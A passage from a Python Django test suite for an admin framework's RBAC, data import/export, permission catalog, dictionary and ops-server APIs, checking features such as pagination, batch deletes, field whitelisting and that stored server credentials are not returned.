            '/admin/api/rbac/regions/create/',
            {'name': '审计测试市', 'code': '990100', 'level': 2, 'parent_id': province_id},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        city_id = response.json()['data']['id']
        page = self.client.get('/admin/api/rbac/regions/?page=1&page_size=10').json()['data']
        self.assertEqual(len(page['list']), min(10, page['total']))
        self.assertEqual(page['page'], 1)
        tree = self.client.get('/admin/api/rbac/regions/tree/').json()['data']
        self.assertGreaterEqual(tree['total'], 2)
        self.assertTrue(any(node['id'] == province_id for node in tree['list']))
        self.assertEqual(
            self.client.delete('/admin/api/rbac/regions/%s/' % province_id).status_code,
            400,
        )
        self.assertEqual(self.client.delete('/admin/api/rbac/regions/%s/' % city_id).status_code, 200)
        self.assertEqual(self.client.delete('/admin/api/rbac/regions/%s/' % province_id).status_code, 200)

        from .permission_registry import PAGE_PERMISSIONS
        for path in (
            '/static/layui/pages/dept.html', '/static/layui/pages/position.html',
            '/static/layui/pages/region.html', '/static/layui/pages/member-level.html',
        ):
            self.assertIn(path, PAGE_PERMISSIONS)

    def test_data_import_export_and_batch_operations(self):
        from django.core.files.uploadedfile import SimpleUploadedFile

        csv_text = (
            'name,code,type,parent_code,leader,phone,email,sort,status,note\n'
            '导入总部,org_hq,1,,张三,13800000000,hq@example.com,1,1,总部\n'
            '导入研发,org_rd,3,org_hq,李四,,,2,1,研发\n'
        )
        upload = SimpleUploadedFile(
            'departments.csv', csv_text.encode('utf-8-sig'), content_type='text/csv'
        )
        response = self.client.post('/admin/api/rbac/data-import/', {
            'resource': 'departments', 'mode': 'upsert', 'file': upload,
        })
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['created'], 2)
        child = Department.objects.get(code='org_rd')
        self.assertEqual(child.parent.code, 'org_hq')

        exported = self.client.get('/admin/api/rbac/data-export/?resource=departments')
        self.assertEqual(exported.status_code, 200)
        text = exported.content.decode('utf-8-sig')
        self.assertIn('name,code,type,parent_code', text)
        self.assertIn('org_hq', text)
        self.assertIn('org_rd', text)

        ids = list(Department.objects.filter(code__in=['org_hq', 'org_rd']).values_list('id', flat=True))
        response = self.client.post(
            '/admin/api/rbac/data-batch-status/',
            {'resource': 'departments', 'ids': ids, 'status': False},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertFalse(Department.objects.filter(id__in=ids, status=True).exists())

        response = self.client.post(
            '/admin/api/rbac/data-batch-delete/',
            {'resource': 'departments', 'ids': ids},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['deleted'], 2)
        self.assertFalse(Department.objects.filter(id__in=ids).exists())

    def test_excel_export_and_import(self):
        import io

        from django.core.files.uploadedfile import SimpleUploadedFile
        from openpyxl import Workbook, load_workbook

        from .models import Position

        Position.objects.create(name='Excel 导出岗', code='excel_export_pos')
        exported = self.client.get(
            '/admin/api/rbac/data-export/?resource=positions&format=xlsx'
        )
        self.assertEqual(exported.status_code, 200)
        self.assertIn('spreadsheetml.sheet', exported['Content-Type'])
        workbook = load_workbook(io.BytesIO(exported.content), read_only=True)
        rows = list(workbook.active.iter_rows(values_only=True))
        self.assertEqual(rows[0], ('name', 'code', 'job_level_id', 'sort', 'status', 'note'))
        self.assertIn('excel_export_pos', [row[1] for row in rows[1:]])

        workbook = Workbook()
        sheet = workbook.active
        sheet.append(['name', 'code', 'sort', 'status', 'note'])
        sheet.append(['Excel 导入岗', 'excel_import_pos', 3, 1, 'imported'])
        output = io.BytesIO()
        workbook.save(output)
        upload = SimpleUploadedFile(
            'positions.xlsx', output.getvalue(),
            content_type='application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
        )
        response = self.client.post('/admin/api/rbac/data-import/', {
            'resource': 'positions', 'mode': 'upsert', 'file': upload,
        })
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['created'], 1)
        self.assertTrue(Position.objects.filter(code='excel_import_pos').exists())

    def test_user_profile_department_and_position_relation(self):
        from .models import Department, Position

        department = Department.objects.create(name='研发部', code='user_dept')
        position = Position.objects.create(name='开发工程师', code='user_pos')
        position2 = Position.objects.create(name='项目经理', code='user_pm')
        response = self.client.post(
            '/admin/api/rbac/users/create/',
            {
                'username': 'org_user', 'password': 'pass12345',
                'nickname': '组织用户', 'phone': '13800000000',
                'email': 'org_user@example.com',
                'department_id': department.id, 'position_id': position.id,
                'position_ids': [position.id, position2.id],
                'position_start_date': '2026-01-01',
            },
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        listed = self.client.get('/admin/api/rbac/users/?keyword=org_user').json()['data']['list']
        self.assertEqual(listed[0]['department_name'], '研发部')
        self.assertEqual(listed[0]['nickname'], '组织用户')
        self.assertEqual(listed[0]['phone'], '13800000000')
        self.assertEqual(listed[0]['email'], 'org_user@example.com')
        self.assertEqual(listed[0]['position_name'], '开发工程师')
        self.assertEqual(set(listed[0]['position_ids']), {position.id, position2.id})
        self.assertEqual(set(listed[0]['position_names']), {'开发工程师', '项目经理'})
        self.assertEqual(listed[0]['position_start_date'], '2026-01-01')
        user_id = listed[0]['id']
        from .models import PositionAssignment
        active = PositionAssignment.objects.filter(
            user_id=user_id, end_date__isnull=True
        )
        self.assertEqual(active.count(), 2)
        self.assertEqual(active.filter(is_primary=True).get().position_id, position.id)
        self.assertEqual(str(active.first().start_date), '2026-01-01')
        history = self.client.get(
            '/admin/api/rbac/users/%s/position-assignments/' % user_id
        )
        self.assertEqual(history.status_code, 200)
        self.assertEqual(len(history.json()['data']['list']), 2)

        non_primary = active.get(position=position2)
        response = self.client.post(
            '/admin/api/rbac/position-assignments/%s/end/' % non_primary.pk,
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        non_primary.refresh_from_db()
        self.assertIsNotNone(non_primary.end_date)
        self.assertFalse(PositionAssignment.objects.filter(
            user_id=user_id, position=position2, end_date__isnull=True
        ).exists())

        options = self.client.get('/admin/api/rbac/users/org-options/').json()['data']
        self.assertIn(department.id, [row['id'] for row in options['departments']])
        self.assertIn(position.id, [row['id'] for row in options['positions']])

        response = self.client.put(
            '/admin/api/rbac/users/%s/update/' % user_id,
            {
                'department_id': None, 'position_id': None, 'position_ids': [],
                'position_start_date': '2026-12-01',
            },
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        listed = self.client.get('/admin/api/rbac/users/?keyword=org_user').json()['data']['list']
        self.assertEqual(listed[0]['department_name'], '')
        self.assertEqual(listed[0]['position_name'], '')
        self.assertEqual(listed[0]['position_ids'], [])
        self.assertEqual(listed[0]['position_names'], [])
        self.assertEqual(listed[0]['position_start_date'], '2026-12-01')

    def test_catalog_permission_code_has_database_unique_key(self):
        from django.db import IntegrityError, transaction
        from .models import Menu

        Menu.objects.create(
            name='唯一权限一', menu_type=3, permission='audit:unique',
            plugin_key='permission_catalog',
        )
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                Menu.objects.create(
                    name='唯一权限二', menu_type=3, permission='audit:unique',
                    plugin_key='permission_catalog',
                )
        Menu.objects.create(name='业务节点一', menu_type=3, permission='audit:unique')
        Menu.objects.create(name='业务节点二', menu_type=3, permission='audit:unique')

    def test_role_scope_node_must_exist_and_be_active(self):
        from .models import Role, ScopeNode

        role = Role.objects.create(name='作用域验证角色', code='scope_verify')
        response = self.client.put(
            '/admin/api/rbac/roles/%s/update/' % role.pk,
            {'scope_node': 'not_exists'}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        ScopeNode.objects.create(code='valid_scope', name='有效作用域', is_active=True)
        response = self.client.put(
            '/admin/api/rbac/roles/%s/update/' % role.pk,
            {'scope_node': 'valid_scope', 'scope_depth': 1}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        role.refresh_from_db()
        self.assertEqual(role.scope_node, 'valid_scope')
        self.assertEqual(role.scope_depth, 1)

    def test_role_copy_rejects_system_role(self):
        from .models import Role

        system_role = Role.objects.create(name='系统源角色', code='system_source', is_system=True)
        response = self.client.post(
            '/admin/api/rbac/roles/%s/copy/' % system_role.pk,
            {'name': '系统副本', 'code': 'system_copy'}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        self.assertFalse(Role.objects.filter(code='system_copy').exists())

    def test_role_list_supports_server_pagination(self):
        array_response = self.client.get('/admin/api/rbac/roles/')
        self.assertIsInstance(array_response.json()['data'], list)
        page_response = self.client.get('/admin/api/rbac/roles/?page=1&page_size=10')
        payload = page_response.json()['data']
        self.assertEqual(page_response.status_code, 200)
        self.assertIn('list', payload)
        self.assertIn('total', payload)
        self.assertEqual(payload['page'], 1)
        self.assertEqual(payload['page_size'], 10)

    def test_permission_catalog_paths_for_buttons(self):
        from .models import Menu
        from .permission_registry import (
            is_page_permission, page_path_for_permission, register_page_permissions,
            repair_permission_paths,
        )

        self.assertTrue(is_page_permission('role:view'))
        self.assertFalse(is_page_permission('role:copy'))
        self.assertEqual(
            page_path_for_permission('role:copy'), '/static/layui/pages/role.html'
        )
        self.assertEqual(
            page_path_for_permission('server:view_log'),
            '/static/layui/pages/log-analysis.html',
        )
        register_page_permissions()
        repair_permission_paths()
        button = Menu.objects.get(
            plugin_key='permission_catalog', permission='role:copy'
        )
        self.assertEqual(button.path, '/static/layui/pages/role.html')

        response = self.client.get(
            '/admin/api/rbac/permission-catalog/?kind=button&keyword=role:copy'
        ).json()['data']
        self.assertTrue(any(row['code'] == 'role:copy' for row in response['list']))
        self.assertTrue(all(row['kind'] == 'button' for row in response['list']))

        response = self.client.get(
            '/admin/api/rbac/permission-catalog/?kind=page&keyword=log:view'
        ).json()['data']
        self.assertTrue(any(row['code'] == 'log:view' for row in response['list']))
        self.assertTrue(all(row['kind'] == 'page' for row in response['list']))

    def test_permission_catalog_supports_server_pagination(self):
        response = self.client.get('/admin/api/rbac/permission-catalog/?page=1&page_size=20')
        self.assertEqual(response.status_code, 200)
        payload = response.json()['data']
        self.assertIn('list', payload)
        self.assertIn('total', payload)
        self.assertIn('page_count', payload)
        self.assertIn('button_count', payload)
        self.assertEqual(payload['page'], 1)
        self.assertEqual(payload['page_size'], 20)

    def test_permission_catalog_rejects_builtin_code_conflict(self):
        from .models import Menu

        parent = Menu.objects.create(
            name='角色中心', menu_type=2, permission='role:view', status=True
        )
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/buttons/create/',
            {'parent_id': parent.pk, 'actions': ['add']},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn('role:add', response.json()['msg'])

    def test_permission_catalog_business_button_create_and_delete(self):
        from .models import Menu

        parent = Menu.objects.create(
            name='审计中心', menu_type=2, permission='audit:view', status=True
        )
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/buttons/create/',
            {'parent_id': parent.pk, 'actions': ['add', 'edit']},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        codes = response.json()['data']['created']
        self.assertIn('audit:add', codes)
        child = Menu.objects.get(
            parent=parent, permission='audit:add', menu_type=3, plugin_key=''
        )
        listed = self.client.get(
            '/admin/api/rbac/permission-catalog/?keyword=audit:add'
        ).json()['data']['list']
        self.assertTrue(any(
            row['id'] == child.pk and row['source'] == 'business' and row['deletable']
            for row in listed
        ))
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/buttons/%s/delete/' % child.pk,
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertFalse(Menu.objects.filter(pk=child.pk).exists())

    def test_role_status_toggle_and_batch_delete(self):
        from .models import Role

        role_a = Role.objects.create(name='状态切换A', code='status_a')
        role_b = Role.objects.create(name='状态切换B', code='status_b')
        system_role = Role.objects.create(
            name='审计系统角色', code='audit_system_role', is_system=True
        )

        response = self.client.post(
            '/admin/api/rbac/roles/%s/status/' % role_a.pk,
            {'status': False}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        role_a.refresh_from_db()
        self.assertFalse(role_a.status)

        response = self.client.post(
            '/admin/api/rbac/roles/%s/status/' % role_a.pk,
            {'status': 'maybe'}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

        response = self.client.post(
            '/admin/api/rbac/roles/%s/status/' % system_role.pk,
            {'status': False}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

        response = self.client.post(
            '/admin/api/rbac/roles/batch-delete/',
            {'ids': [role_a.pk, role_b.pk]}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['deleted'], 2)
        self.assertFalse(Role.objects.filter(pk__in=[role_a.pk, role_b.pk]).exists())

        response = self.client.post(
            '/admin/api/rbac/roles/batch-delete/',
            {'ids': [system_role.pk]}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

    def test_permission_catalog_can_toggle_non_core_codes(self):
        from .permission_registry import PAGE_PERMISSIONS, register_page_permissions

        register_page_permissions()
        self.assertIn('/static/layui/pages/permission.html', PAGE_PERMISSIONS)
        listed = self.client.get('/admin/api/rbac/permission-catalog/').json()['data']
        self.assertGreater(listed['total'], 10)
        self.assertGreater(listed['page_count'], 1)
        self.assertTrue(any(row['code'] == 'permission:view' for row in listed['list']))

        protected = Menu.objects.get(plugin_key='permission_catalog', permission='permission:view')
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/%s/status/' % protected.pk,
            {'status': False}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

        target = Menu.objects.get(plugin_key='permission_catalog', permission='dict:view')
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/%s/status/' % target.pk,
            {'status': False}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        target.refresh_from_db()
        self.assertFalse(target.status)
        response = self.client.post(
            '/admin/api/rbac/permission-catalog/%s/status/' % target.pk,
            {'status': True}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        target.refresh_from_db()
        self.assertTrue(target.status)

    def test_region_seed_contains_street_level_data(self):
        import json
        from pathlib import Path

        seed = Path(__file__).resolve().parent / 'data' / 'china_streets.json'
        payload = json.loads(seed.read_text(encoding='utf-8'))
        rows = payload['regions']
        self.assertGreaterEqual(len(rows), 40000)
        self.assertEqual(payload['max_level'], 4)
        self.assertTrue(all(row['level'] == 4 for row in rows))
        self.assertTrue(all(row['parent_code'] for row in rows))
        self.assertIn('110101001', {row['code'] for row in rows[:500]})

    def test_region_seed_contains_village_level_data(self):
        import gzip
        import json
        from pathlib import Path

        seed = Path(__file__).resolve().parent / 'data' / 'china_villages.json.gz'
        payload = json.loads(gzip.decompress(seed.read_bytes()).decode('utf-8'))
        rows = payload['regions']
        self.assertGreaterEqual(len(rows), 600000)
        self.assertEqual(payload['max_level'], 5)
        self.assertTrue(all(row['level'] == 5 for row in rows))
        self.assertTrue(all(row['parent_code'] for row in rows))
        self.assertIn('110101001001', {row['code'] for row in rows[:500]})

    def test_region_seed_contains_full_province_city_county_data(self):
        import json
        from pathlib import Path

        seed = Path(__file__).resolve().parent / 'data' / 'china_regions.json'
        payload = json.loads(seed.read_text(encoding='utf-8'))
        rows = payload['regions']
        self.assertGreaterEqual(len(rows), 3000)
        self.assertGreaterEqual(sum(1 for row in rows if row['level'] == 1), 30)
        self.assertGreaterEqual(sum(1 for row in rows if row['level'] == 2), 300)
        self.assertGreaterEqual(sum(1 for row in rows if row['level'] == 3), 2000)
        self.assertEqual(payload['source_name'], '民政部国家地名信息库')

    def test_role_code_conflict_is_rejected_atomically(self):
        from .permission_registry import register_page_permissions

        register_page_permissions()
        catalog = Menu.objects.get(permission='user:view', plugin_key='permission_catalog')
        role = Role.objects.create(name='审计原子角色', code='audit_atomic_role')
        role.menus.add(catalog)
        Role.objects.create(name='冲突管理员', code='admin')

        response = self.client.put(
            '/admin/api/rbac/roles/%s/update/' % role.pk,
            {'name': '冲突角色', 'code': 'admin', 'menu_ids': [catalog.id]},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        role.refresh_from_db()
        self.assertEqual(role.name, '审计原子角色')
        self.assertEqual(role.code, 'audit_atomic_role')
        self.assertEqual(list(role.menus.values_list('id', flat=True)), [catalog.id])

    def test_unknown_resource_serializer_fails_closed(self):
        from .serializers import serialize_instance

        request = RequestFactory().get('/admin/api/example/')
        request.user = self.admin
        self.assertEqual(
            serialize_instance(
                {'id': 1, 'password': 'should-not-leak', 'secret': 'x'},
                request, 'rbac.Unknown',
            ),
            {},
        )

    def test_standard_table_defaults_to_html_escape(self):
        from pathlib import Path

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/js/common.js').read_text(encoding='utf-8')
        self.assertIn('settings.escape = settings.escape !== false;', source)

    def test_dictionary_crud_and_options_api(self):
        create = self.client.post(
            '/admin/api/rbac/dictionaries/create/',
            {'code': 'audit_order_status', 'name': '订单状态', 'status': True, 'sort': 1},
            content_type='application/json',
        )
        self.assertEqual(create.status_code, 200)
        dict_id = create.json()['data']['id']

        item = self.client.post(
            '/admin/api/rbac/dictionaries/%s/items/create/' % dict_id,
            {'label': '待支付', 'value': 'pending', 'sort': 1, 'status': True, 'is_default': True},
            content_type='application/json',
        )
        self.assertEqual(item.status_code, 200)
        item_id = item.json()['data']['id']

        listed = self.client.get('/admin/api/rbac/dictionaries/?keyword=audit_order_status')
        self.assertEqual(listed.status_code, 200)
        row = listed.json()['data']['list'][0]
        self.assertEqual(row['code'], 'audit_order_status')
        self.assertEqual(row['item_count'], 1)

        options = self.client.get('/admin/api/rbac/dictionaries/options/audit_order_status/')
        self.assertEqual(options.status_code, 200)
        self.assertEqual(options.json()['data'][0]['value'], 'pending')
        self.assertTrue(options.json()['data'][0]['is_default'])

        disabled = self.client.put(
            '/admin/api/rbac/dictionary-items/%s/' % item_id,
            {'label': '待支付', 'value': 'pending', 'status': False},
            content_type='application/json',
        )
        self.assertEqual(disabled.status_code, 200)
        self.assertEqual(
            self.client.get('/admin/api/rbac/dictionaries/options/audit_order_status/').json()['data'],
            [],
        )

    def test_system_dictionary_cannot_be_deleted(self):
        from .models import Dictionary

        obj = Dictionary.objects.create(
            code='audit_system_dict', name='系统字典', is_system=True,
        )
        response = self.client.delete('/admin/api/rbac/dictionaries/%s/' % obj.pk)
        self.assertEqual(response.status_code, 400)
        self.assertTrue(Dictionary.objects.filter(pk=obj.pk).exists())

    def test_role_page_has_reference_style_permission_grant_dialog(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/role.html').read_text(encoding='utf-8')
        self.assertIn('permissionDialogTpl', source)
        self.assertIn("lay-event=\"grant\"", source)
        self.assertIn('permissionSearch', source)
        self.assertIn('permissionExpandAll', source)

    def test_user_page_has_reference_style_list_interactions(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/user.html').read_text(encoding='utf-8')
        self.assertIn('ref-toolbar', source)
        self.assertIn('batchDeleteBtn', source)
        self.assertIn("lay-filter=\"userStatus\"", source)
        self.assertIn("type: 'checkbox'", source)
        self.assertIn('action-chip', source)

    def test_new_user_default_theme_is_light(self):
        user = get_user_model().objects.create_user(username='audit_light_theme', password='pass12345')
        self.assertEqual(user.theme, '默认浅色')

    def test_builtin_button_permissions_are_pre_registered(self):
        from .permission_registry import permission_catalog, register_page_permissions

        created = register_page_permissions()
        self.assertGreater(len(created), 0)
        for code in permission_catalog():
            self.assertTrue(
                Menu.objects.filter(permission=code, status=True, visible=True).exists(),
                'permission %s is not registered' % code,
            )

    def test_business_api_field_whitelist_removes_unregistered_fields(self):
        from .serializers import serialize_instance

        request = RequestFactory().get('/admin/api/rbac/users/')
        request.user = self.admin
        row = {
            'id': 1,
            'username': 'whitelist',
            'password_hash': 'should-not-leak',
            'internal_marker': 'should-not-leak',
            'roles': [{
                'id': 2, 'name': '审计角色', 'code': 'audit_role',
                'description': 'should-not-leak', 'max_users': 10,
            }],
        }
        data = serialize_instance(row, request, 'rbac.User')
        self.assertEqual(data['id'], 1)
        self.assertEqual(data['username'], 'whitelist')
        self.assertNotIn('password_hash', data)
        self.assertNotIn('internal_marker', data)
        self.assertEqual(
            data['roles'],
            [{'id': 2, 'name': '审计角色', 'code': 'audit_role'}],
        )

    def test_abac_field_policy_can_hide_registered_field(self):
        from .models import AbacPolicy
        from .serializers import serialize_instance

        AbacPolicy.objects.create(
            name='hide phone', resource='rbac.User', action='view',
            field='phone', effect='allow', expression="user.username == 'nobody'",
            priority=1,
        )
        request = RequestFactory().get('/admin/api/rbac/users/')
        request.user = self.user
        data = serialize_instance(
            {'id': 1, 'username': 'audit_user', 'phone': '13800000000'},
            request, 'rbac.User',
        )
        self.assertIn('username', data)
        self.assertNotIn('phone', data)

    def test_angular_standalone_bootstrap_example_exists(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/sdk/angular/standalone.ts').read_text(encoding='utf-8')
        self.assertIn('provideLayuiPermission', source)
        self.assertIn('layuiPermissionGuard', source)
        self.assertIn('bootstrapLayuiStandalone', source)

    def test_virtual_table_supports_column_configuration(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/js/common.js').read_text(encoding='utf-8')
        self.assertIn('columnsConfigurable', source)
        self.assertIn('setColumnConfig', source)
        self.assertIn('openColumnSettings', source)

    def test_user_batch_delete_protects_current_and_admins(self):
        User = get_user_model()
        target = User.objects.create_user(username='audit_batch_target', password='pass12345')
        superuser = User.objects.create_user(username='audit_batch_admin', password='pass12345')
        superuser.is_superuser = True
        superuser.save()

        response = self.client.post(
            '/admin/api/rbac/users/batch-delete/',
            {'ids': [target.id, superuser.id, self.admin.id]},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertEqual(data['deleted'], 1)
        self.assertEqual(data['deleted_ids'], [target.id])
        self.assertEqual(len(data['skipped']), 2)
        self.assertFalse(User.objects.filter(pk=target.pk).exists())
        self.assertTrue(User.objects.filter(pk=superuser.pk).exists())
        self.assertTrue(User.objects.filter(pk=self.admin.pk).exists())

        invalid = self.client.post(
            '/admin/api/rbac/users/batch-delete/',
            {'ids': []},
            content_type='application/json',
        )
        self.assertEqual(invalid.status_code, 400)

    def test_server_detail_never_returns_credentials(self):
        import os

        from cryptography.fernet import Fernet
        from django.test import Client

        from django_layuix.ops.models import Server

        with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': Fernet.generate_key().decode()}):
            server = Server.objects.create(
                name='audit-secret-server', host='127.0.0.1', port=22,
                username='root', auth_type='password', password='secret-password',
                private_key='secret-key',
            )
        client = Client()
        force_login_with_token(client, self.admin)
        response = client.get('/admin/api/ops/servers/%s/detail/' % server.pk)
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertIn('host', data)
        self.assertNotIn('password', data)
        self.assertNotIn('private_key', data)

    def test_ops_fernet_keys_use_settings_before_environment(self):
        import os
        from unittest import mock

        from cryptography.fernet import Fernet
        from django.test import override_settings

        from django_layuix.ops.crypto import _load_keys

        key = Fernet.generate_key().decode()
        old_key = Fernet.generate_key().decode()
        with override_settings(
            LAYUIX_OPS_FERNET_KEY=key,
            LAYUIX_OPS_FERNET_OLD_KEYS=[old_key],
        ):
            with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': 'bad'}):
                current, old_keys = _load_keys()
        self.assertEqual(current, key)
        self.assertEqual(old_keys, [old_key])

    def test_settings_templates_expose_fernet_key_config(self):
        root = Path(__file__).resolve().parents[2]
        templates = root / 'django_layuix' / 'settings_templates'
        for name in ('settings_ops.py', 'settings_all.py'):
            source = (templates / name).read_text(encoding='utf-8')
            with self.subTest(name=name):
                self.assertIn(
                    "LAYUIX_OPS_FERNET_KEY = os.environ.get('LAYUIX_OPS_FERNET_KEY', '')",
                    source,
                )
                self.assertIn('LAYUIX_OPS_FERNET_OLD_KEYS = [', source)

    def test_settings_templates_expose_multi_tenant_switch(self):
        root = Path(__file__).resolve().parents[2]
        templates = root / 'django_layuix' / 'settings_templates'
        for name in ('settings_rbac.py', 'settings_ops.py', 'settings_ai.py', 'settings_all.py'):
            source = (templates / name).read_text(encoding='utf-8')
            with self.subTest(name=name):
                self.assertIn(
                    "LAYUIX_ENABLE_MULTI_TENANT = os.environ.get('LAYUIX_ENABLE_MULTI_TENANT', '0') == '1'",
                    source,
                )
        env_example = (root / 'example' / '.env.example').read_text(encoding='utf-8')
        self.assertIn('LAYUIX_ENABLE_MULTI_TENANT=0', env_example)

    def test_ai_analysis_prompt_docs_are_current(self):
        root = Path(__file__).resolve().parents[2]
        for name in (
            'README.md', 'docs/OPS_AI_INTEGRATION.md', 'docs/CONFIG_REFERENCE.md',
        ):
            text = (root / name).read_text(encoding='utf-8')
            with self.subTest(name=name):
                self.assertNotIn('不是可配置的提示词功能', text)
                self.assertIn('LAYUIX_AI_LOG_ANALYSIS_PROMPT', text)
        templates = root / 'django_layuix' / 'settings_templates'
        for name in ('settings_rbac.py', 'settings_ops.py', 'settings_ai.py', 'settings_all.py'):
            text = (templates / name).read_text(encoding='utf-8')
            with self.subTest(name=name):
                self.assertIn('LAYUIX_AI_LOG_ANALYSIS_PROMPT', text)
                self.assertIn('模型配置中的 max_tokens 优先', text)
        ops_doc = (root / 'docs' / 'OPS_AI_INTEGRATION.md').read_text(encoding='utf-8')
        self.assertIn('0008_aimodelconfig_max_tokens', ops_doc)
        scripts_doc = (root / 'scripts' / 'README.md').read_text(encoding='utf-8')
        self.assertIn('0008', scripts_doc)
        self.assertIn('python manage.py migrate', scripts_doc)

    def test_ops_crypto_config_error_returns_readable_message(self):
        import os
        from unittest import mock

        from django.test import Client, override_settings

        client = Client()
        force_login_with_token(client, self.admin)
        payload = {
            'name': 'crypto-config-test', 'host': '127.0.0.1', 'port': 22,
            'username': 'root', 'auth_type': 'password', 'password': 'secret',
            'private_key': '', 'description': '', 'scope_node': '', 'is_active': True,
        }
        with override_settings(LAYUIX_OPS_FERNET_KEY=''), mock.patch.dict(
            os.environ, {'LAYUIX_OPS_FERNET_KEY': ''}
        ):
            response = client.post(
                '/admin/api/ops/servers/create/', payload, content_type='application/json'
            )
        self.assertEqual(response.status_code, 500)
        self.assertEqual(response.json()['msg'], '请联系管理员更新配置！')

    def test_api_exception_middleware_returns_generic_message(self):
        from django.test import RequestFactory

        from django_layuix.rbac.middleware import ApiExceptionResponseMiddleware

        middleware = ApiExceptionResponseMiddleware(lambda request: None)
        request = RequestFactory().get('/admin/api/rbac/some-endpoint/')
        response = middleware.process_exception(request, ValueError('boom'))
        self.assertEqual(response.status_code, 500)
        self.assertEqual(
            json.loads(response.content.decode('utf-8')),
            {'code': 500, 'msg': '请联系管理员！'},
        )
        self.assertIsNone(
            middleware.process_exception(RequestFactory().get('/static/test/'), ValueError('boom'))
        )

    def test_server_list_filters_keyword_auth_type_and_status(self):
        from django.test import Client

        from django_layuix.ops.models import Server

        client = Client()
        force_login_with_token(client, self.admin)
        active = Server.objects.create(
            name='查询服务器A', host='10.0.0.1', port=22, username='root',
            auth_type='password', description='prod-web', is_active=True,
        )
        key_server = Server.objects.create(
            name='查询服务器B', host='10.0.0.2', port=22, username='deploy',
            auth_type='key', description='staging', is_active=True,
        )
        disabled = Server.objects.create(
            name='停用服务器C', host='10.0.0.3', port=22, username='root',
            auth_type='password', description='old', is_active=False,
        )

        def ids_for(query):
            response = client.get('/admin/api/ops/servers/?' + query)
            self.assertEqual(response.status_code, 200)
            return {row['id'] for row in response.json()['data']['list']}

        self.assertEqual(ids_for('keyword=10.0.0.2'), {key_server.pk})
        self.assertEqual(ids_for('auth_type=key'), {key_server.pk})
        self.assertEqual(ids_for('status=0'), {disabled.pk})
        all_ids = ids_for('page=1&page_size=50')
        self.assertIn(active.pk, all_ids)
        self.assertIn(key_server.pk, all_ids)
        self.assertIn(disabled.pk, all_ids)

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html').read_text(
            encoding='utf-8-sig'
        )
        for marker in (
            'serverKeyword', 'serverAuthType', 'serverStatus',
            'searchServerBtn', 'resetServerBtn', 'where: currentWhere()',
            'keyword:', 'auth_type:', 'status:',
        ):
            self.assertIn(marker, source)
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'server.allAuthType': '全部认证方式'", i18n)
        self.assertIn("'server.searchPlaceholder': '搜索名称/主机地址/用户名/描述'", i18n)
        self.assertIn("'server.allAuthType': 'All auth types'", i18n)

    def test_ai_config_search_matches_chinese_provider_label(self):
        from django_layuix.ops.models import AIModelConfig

        config = AIModelConfig.objects.create(
            name='agnes', provider='custom', model='agnes-2.0-flash',
            api_key='sk-test', base_url='https://api.agnes-ai.cn/v1',
        )
        force_login_with_token(self.client, self.admin)

        for keyword in ('自定义', 'custom', 'agnes'):
            response = self.client.get(
                '/admin/api/ai/config/list/',
                {'page': 1, 'page_size': 10, 'keyword': keyword},
            )
            self.assertEqual(response.status_code, 200)
            payload = response.json()['data']
            self.assertIn(str(config.pk), {row['id'] for row in payload['list']}, keyword)

    def test_role_permission_tree_echoes_exact_parent_ids(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/role.html').read_text(encoding='utf-8')
        self.assertIn('syncTreeParentStates', source)
        self.assertIn('applyExactTreeChecks', source)
        self.assertIn('Object.keys(checkedSet)', source)
        self.assertIn('idSet[String(checkedIds[i])]', source)

    def test_unregistered_permission_is_denied(self):
        from .permission_registry import is_registered_permission

        self.assertFalse(is_registered_permission('audit:unregistered'))
        self.assertFalse(has_permission(self.admin, 'audit:unregistered'))
        self.assertFalse(self.admin.has_perm('audit:unregistered'))

    def test_registered_builtin_permission_is_available(self):
        from .permission_registry import is_registered_permission

        self.assertTrue(is_registered_permission('menu:view'))
